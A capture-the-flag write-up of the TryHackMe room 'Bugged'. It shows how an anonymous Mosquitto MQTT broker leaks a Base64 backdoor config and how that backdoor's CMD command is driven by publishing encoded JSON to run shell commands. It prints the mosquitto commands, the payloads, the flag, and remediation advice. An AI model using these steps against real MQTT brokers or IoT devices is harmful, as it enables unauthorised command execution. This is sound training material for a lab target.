# TryHackMe – Bugged

- **Platform:** TryHackMe
- **Room:** Bugged
- **Category:** IoT / Network / MQTT
- **Target:** `10.113.130.6`
- **Flags:** `flag.txt`
- **Key vectors:** Unauthenticated Mosquitto MQTT broker (port `1883/tcp`) → wildcard `#` subscription → Base64-encoded backdoor config leak → Base64 JSON command protocol → OS command execution via `CMD`

---

## Summary

The **Bugged** room centers on an IoT network using an unencrypted **MQTT** broker on the default port `1883/tcp`. Because the broker allowed anonymous connections, subscribing to the `#` wildcard exposed all traffic, including a Base64-encoded configuration for a backdoor running on the target.

Analyzing the backdoor's message format showed that it listens on a dedicated `sub_topic` for Base64-encoded JSON payloads and supports executing shell commands via `CMD`. Using that functionality, we enumerated the working directory and retrieved `flag.txt`.

---

## 1. Reconnaissance

### 1.1 Port scanning

An initial `nmap` scan revealed an open **Mosquitto MQTT** broker on port `1883/tcp`:

```text
PORT     STATE SERVICE VERSION
1883/tcp open  mqtt    Mosquitto
```

### 1.2 Anonymous MQTT subscription (wildcard `#`)

To check whether the broker permitted anonymous access and inspect active topics, we subscribed to all topics (`#`) in verbose mode (`-v`):

```bash
mosquitto_sub -h 10.113.130.6 -p 1883 -t "#" -v
```

The connection succeeded without authentication and immediately captured a Base64-encoded message on `yR3gPp0r8Y/AGlaMxmHJe/qV66JF5qmH/config`:

```text
yR3gPp0r8Y/AGlaMxmHJe/qV66JF5qmH/config eyJpZCI6ImNkZDFiMWMwLTFjNDAtNGIwZi04ZTIyLTYxYjM1NzU0OGI3ZCIsInJlZ2lzdGVyZWRfY29tbWFuZHMiOlsiSEVMUCIsIkNNRCIsIlNZUyJdLCJwdWJfdG9waWMiOiJVNHZ5cU5sUXRmLzB2b3ptYVp5TFQvMTVIOVRGNkNIZy9wdWIiLCJzdWJfdG9waWMiOiJYRDJyZlI5QmV6L0dxTXBSU0VvYmgvVHZMUWVoTWcwRS9zdWIifQ==
```

### 1.3 Decoding the backdoor configuration

Decoding the Base64 payload yielded a JSON configuration object:

```json
{
  "id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d",
  "registered_commands": [
    "HELP",
    "CMD",
    "SYS"
  ],
  "pub_topic": "U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub",
  "sub_topic": "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub"
}
```

Key communication parameters:
- **Backdoor ID:** `cdd1b1c0-1c40-4b0f-8e22-61b357548b7d`
- **Registered commands:** `HELP`, `CMD`, `SYS`
- **Output topic (`pub_topic`):** `U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub` (where responses are published)
- **Input topic (`sub_topic`):** `XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub` (where commands are received)

---

## 2. Protocol Analysis

In a separate terminal, we subscribed to the backdoor's output topic (`pub_topic`) to observe responses:

```bash
mosquitto_sub -h 10.113.130.6 -p 1883 -t "U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub" -v
```

### 2.1 Probing the message format (raw JSON)

First, we published an unencoded (raw) JSON payload to `sub_topic`:

```bash
mosquitto_pub -h 10.113.130.6 -p 1883 -t "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub" \
  -m '{"id":"cdd1b1c0-1c40-4b0f-8e22-61b357548b7d", "cmd": "CMD", "arg": "id"}'
```

The service replied on `pub_topic` with a Base64-encoded error message:

```text
U4vyqNlQtf/0vozmaZyLT/15H9TF6CHg/pub SW52YWxpZCBtZXNzYWdlIGZvcm1hdC4KRm9ybWF0OiBiYXNlNjQoeyJpZCI6ICI8YmFja2Rvb3IgaWQ+IiwgImNtZCI6ICI8Y29tbWFuZD4iLCAiYXJnIjogIjxhcmd1bWVudD4ifSk=
```

Decoding it revealed the expected schema:

```text
Invalid message format.
Format: base64({"id": "<backdoor id>", "cmd": "<command>", "arg": "<argument>"})
```

### 2.2 Querying `HELP`

Encoding the JSON payload in Base64 and publishing it to `sub_topic`:

```bash
PAYLOAD=$(printf '{"id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d", "cmd": "HELP", "arg": ""}' | base64 -w0)
mosquitto_pub -h 10.113.130.6 -p 1883 -t "XD2rfR9Bez/GqMpRSEobh/TvLQehMg0E/sub" -m "$PAYLOAD"
```

Decoding the response from `pub_topic` confirmed the available commands:

```json
{
  "id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d",
  "response": "Message format:\n Base64({\n \"id\": \"<Backdoor ID>\",\n \"cmd\": \"<Command>\",\n \"arg\": \"<arg>\",\n })\n\nCommands:\n HELP: Display help message (takes no arg)\n CMD: Run a shell command\n SYS: Return system information (takes no arg)\n"
}
```

---

## 3. Exploitation & Flag Retrieval

Because `CMD` executes arbitrary shell commands passed in `arg`, we can send Base64-encoded JSON payloads using the same pattern (`printf '...' | base64 -w0` or CyberChef's `To Base64`) and decode the responses from `pub_topic`.

### 3.1 Confirming code execution (`id`)

Payload:
```json
{"id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d", "cmd": "CMD", "arg": "id"}
```

Decoded response:
```text
uid=1000(challenge) gid=1000(challenge) groups=1000(challenge)
```

### 3.2 Listing files (`ls`)

Payload:
```json
{"id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d", "cmd": "CMD", "arg": "ls"}
```

Decoded response showed `flag.txt` in the working directory.

### 3.3 Reading the flag (`cat flag.txt`)

Payload:
```json
{"id": "cdd1b1c0-1c40-4b0f-8e22-61b357548b7d", "cmd": "CMD", "arg": "cat flag.txt"}
```

Decoded response:
```text
flag{18d44fc0707ac8dc8be45bb83db54013}
```

**Flag:** `flag{18d44fc0707ac8dc8be45bb83db54013}`

---

## 4. Attack Chain & Root Cause

| Stage | Vector | Root cause |
|---|---|---|
| Recon | Open MQTT broker on `1883/tcp` | Mosquitto exposed without authentication (`allow_anonymous true`) or TLS. |
| Config discovery | Wildcard `#` subscription | No topic-level ACLs; any client can subscribe to all topics and read sensitive `/config` messages. |
| Protocol discovery | Error message disclosure | Verbose validation error revealed the exact Base64 JSON schema required by the service. |
| Exploitation | Remote command execution via `CMD` | Backdoor service executes untrusted message arguments directly in a system shell. |

---

## 5. Remediation & Takeaways

- **Disable anonymous access:** Set `allow_anonymous false` in Mosquitto and enforce authentication via credentials or client certificates.
- **Enforce topic ACLs:** Restrict clients to only the topics they need and block global wildcard (`#`) subscriptions for unprivileged accounts.
- **Encrypt MQTT traffic:** Move from plaintext port `1883` to MQTTS over TLS on port `8883`.
- **Never treat Base64 as security:** Base64 is encoding, not encryption or authentication; never rely on obfuscated topics or encoded payloads to protect control channels.
- **Eliminate shell execution:** Never pass untrusted message-queue inputs directly to a system shell.
